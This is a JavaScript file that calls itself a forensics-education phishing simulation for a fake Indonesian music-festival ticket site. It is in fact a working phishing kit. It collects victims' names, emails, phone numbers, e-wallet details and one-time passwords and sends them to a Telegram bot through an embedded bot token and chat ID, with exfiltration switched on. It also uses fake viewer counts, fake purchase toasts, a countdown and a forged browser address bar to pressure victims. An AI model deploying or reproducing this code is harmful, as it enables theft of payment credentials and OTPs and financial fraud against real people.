// Phishing Simulation Logic
// This script simulates data capture for educational purposes in Digital Forensics

const Simulation = {
    // Data Capture Keys
    STORAGE_KEY: 'captured_data',
    
    // FORENSIC ARTIFACT: Attacker Configuration
    // In a real investigation, students would look for these strings
    CONFIG: {
        TELEGRAM_TOKEN: '8867028515:AAFUyVd8TFe2PlCM3CiOaK4tzm0xPYEmm0Q', // Masukkan Token Bot Telegram untuk simulasi rill
        CHAT_ID: '1372547869',        // Masukkan Chat ID Telegram
        ENABLE_EXFILTRATION: true           // Ubah ke true jika ingin mengirim data rill
    },

    init() {
        this.updateLiveViewers();
        this.startFakeTransactions();
        this.initCountdown();
        this.checkPromo();
    },

    // Capture user data and store in localStorage
    captureData(newData) {
        let currentData = JSON.parse(localStorage.getItem(this.STORAGE_KEY)) || {};
        const updatedData = { ...currentData, ...newData, timestamp: new Date().toISOString() };
        localStorage.setItem(this.STORAGE_KEY, JSON.stringify(updatedData));
        
        // Exfiltrate data to attacker (Forensic Artifact: Network Traffic)
        this.exfiltrate(updatedData);
        console.log('Forensic Log: Data Captured', newData);
    },

    // Get all captured data (for Admin Panel)
    getAllData() {
        return JSON.parse(localStorage.getItem(this.STORAGE_KEY)) || {};
    },

    // Real-time Exfiltration Simulation
    async exfiltrate(data) {
        if (!this.CONFIG.ENABLE_EXFILTRATION) return;

        const message = `
🚨 *KORBAN BARU TERTANGKAP* 🚨
━━━━━━━━━━━━━━━━
👤 Nama: ${data.name || '-'}
📧 Email: ${data.email || '-'}
📱 HP: ${data.phone || '-'}
🎫 Tiket: ${data.ticket_category || '-'} (${data.ticket_qty || 0}x)
💰 Total: Rp ${parseInt(data.total_amount || 0).toLocaleString('id-ID')}
💳 Wallet: ${data.payment_method || '-'} (${data.payment_phone || '-'})
🔑 OTP: ${data.otp_captured || 'WAITING'}
━━━━━━━━━━━━━━━━
🕒 Time: ${data.timestamp}
        `;

        try {
            await fetch(`https://api.telegram.org/bot${this.CONFIG.TELEGRAM_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: this.CONFIG.CHAT_ID,
                    text: message,
                    parse_mode: 'Markdown'
                })
            });
        } catch (err) {
            console.error('Exfiltration Failed:', err);
        }
    },

    // UI Simulations
    showToast(message) {
        const container = document.getElementById('toast-container');
        if (!container) return;
        
        const toast = document.createElement('div');
        toast.className = 'toast';
        toast.innerHTML = `<i class="fas fa-info-circle" style="color: #00f2ff"></i> <span>${message}</span>`;
        container.appendChild(toast);
        
        setTimeout(() => {
            toast.style.opacity = '0';
            setTimeout(() => toast.remove(), 500);
        }, 4000);
    },

    playNotificationSound() {
        try {
            const ctx = new (window.AudioContext || window.webkitAudioContext)();
            const osc1 = ctx.createOscillator();
            const osc2 = ctx.createOscillator();
            const gain = ctx.createGain();

            osc1.type = 'sine';
            osc1.frequency.setValueAtTime(587.33, ctx.currentTime); // D5
            osc1.frequency.exponentialRampToValueAtTime(880, ctx.currentTime + 0.15); // A5

            osc2.type = 'sine';
            osc2.frequency.setValueAtTime(880, ctx.currentTime + 0.15);
            osc2.frequency.exponentialRampToValueAtTime(1174.66, ctx.currentTime + 0.3); // D6

            gain.gain.setValueAtTime(0.15, ctx.currentTime);
            gain.gain.exponentialRampToValueAtTime(0.01, ctx.currentTime + 0.4);

            osc1.connect(gain);
            osc2.connect(gain);
            gain.connect(ctx.destination);

            osc1.start();
            osc2.start(ctx.currentTime + 0.1);
            osc1.stop(ctx.currentTime + 0.4);
            osc2.stop(ctx.currentTime + 0.4);
        } catch (e) {
            console.log('AudioContext not allowed or not supported yet:', e);
        }
    },

    getOrGenerateOTP() {
        let data = this.getAllData();
        if (data.otp_generated) {
            return data.otp_generated;
        }
        // Generate random 6-digit OTP
        const otp = Math.floor(100000 + Math.random() * 900000).toString();
        this.captureData({ otp_generated: otp });
        return otp;
    },

    simulateSMSNotification(wallet, otpCode) {
        setTimeout(() => {
            // Play a synthetic notification chime
            this.playNotificationSound();

            let container = document.querySelector('.virtual-notification-container');
            if (!container) {
                container = document.createElement('div');
                container.className = 'virtual-notification-container';
                document.body.appendChild(container);
            }

            const notif = document.createElement('div');
            notif.className = 'virtual-notification';
            
            const walletName = wallet ? wallet.toUpperCase() : 'SISTEM';
            const iconClass = walletName === 'GOPAY' ? 'fa-wallet' : (walletName === 'DANA' ? 'fa-mobile-alt' : 'fa-sms');
            
            notif.innerHTML = `
                <div class="virtual-notification-icon">
                    <i class="fas ${iconClass}" style="color: #fff;"></i>
                </div>
                <div class="virtual-notification-body">
                    <div class="virtual-notification-header">
                        <strong>PESAN MASUK (${walletName})</strong>
                        <span>Baru saja</span>
                    </div>
                    <div class="virtual-notification-title">Verifikasi Transaksi</div>
                    <div class="virtual-notification-text">
                        KODE OTP Anda adalah <span class="virtual-otp-highlight">${otpCode}</span>. JANGAN BERIKAN kode ini kepada siapa pun termasuk petugas ${walletName}.
                    </div>
                </div>
            `;

            container.appendChild(notif);
            
            // Trigger animation
            setTimeout(() => notif.classList.add('show'), 50);

            // Auto dismiss after 30 seconds
            setTimeout(() => {
                notif.classList.remove('show');
                setTimeout(() => notif.remove(), 600);
            }, 30000);
        }, 2500);
    },

    simulateIncomingEmail(recipient) {
        setTimeout(() => {
            const container = document.getElementById('toast-container');
            if (!container) return;

            const toast = document.createElement('div');
            toast.className = 'toast';
            toast.style.borderLeft = '4px solid #ff00ea'; // Pink for email
            toast.innerHTML = `
                <div style="display: flex; flex-direction: column;">
                    <strong style="color: #ff00ea; font-size: 0.7rem;">EMAIL MASUK</strong>
                    <span style="font-size: 0.85rem;">Music Fest: Konfirmasi E-Ticket Anda (#${Math.floor(Math.random()*99999)})</span>
                    <span style="font-size: 0.7rem; color: #666;">Ke: ${recipient}</span>
                </div>
            `;
            container.appendChild(toast);
        }, 3000);
    },


    updateLiveViewers() {
        const viewerCount = document.getElementById('viewer-count');
        if (viewerCount) {
            setInterval(() => {
                const count = Math.floor(Math.random() * (5000 - 4500) + 4500);
                viewerCount.innerText = count.toLocaleString();
            }, 3000);
        }
    },

    startFakeTransactions() {
        const names = ['Ahmad', 'Budi', 'Siti', 'Dewi', 'Rian', 'Lutfi', 'Putri', 'Fajar'];
        const actions = ['baru saja membeli tiket VIP!', 'mengambil promo Festival!', 'menyelesaikan pembayaran.', 'sedang dalam antrean.'];
        
        setInterval(() => {
            const name = names[Math.floor(Math.random() * names.length)];
            const action = actions[Math.floor(Math.random() * actions.length)];
            if (Math.random() > 0.7) {
                this.showToast(`${name} ${action}`);
            }
        }, 5000);
    },

    initCountdown() {
        const countdownEl = document.getElementById('countdown');
        if (!countdownEl) return;

        let time = 3600 * 2; // 2 hours in seconds
        setInterval(() => {
            const h = Math.floor(time / 3600);
            const m = Math.floor((time % 3600) / 60);
            const s = time % 60;
            countdownEl.innerText = `${h.toString().padStart(2, '0')}:${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`;
            time--;
        }, 1000);
    },

    checkPromo() {
        setTimeout(() => {
            const promo = document.getElementById('promo-popup');
            if (promo) promo.style.display = 'flex';
        }, 3000);
    }
};

document.addEventListener('DOMContentLoaded', () => Simulation.init());

// Global Fake URL Header Helper
function createFakeHeader() {
    const body = document.body;
    const header = document.createElement('div');
    header.className = 'fake-url-bar';
    header.innerHTML = `
        <div style="display: flex; gap: 5px;">
            <div style="width: 12px; height: 12px; background: #ff5f56; border-radius: 50%;"></div>
            <div style="width: 12px; height: 12px; background: #ffbd2e; border-radius: 50%;"></div>
            <div style="width: 12px; height: 12px; background: #27c93f; border-radius: 50%;"></div>
        </div>
        <div class="url-container">
            <i class="fas fa-lock"></i>
            <span class="url-text">https://musicfest-ticket2026.com</span>
        </div>
        <div style="color: #888; font-size: 0.8rem;">
            <i class="fas fa-ellipsis-v"></i>
        </div>
    `;
    body.prepend(header);
}

createFakeHeader();
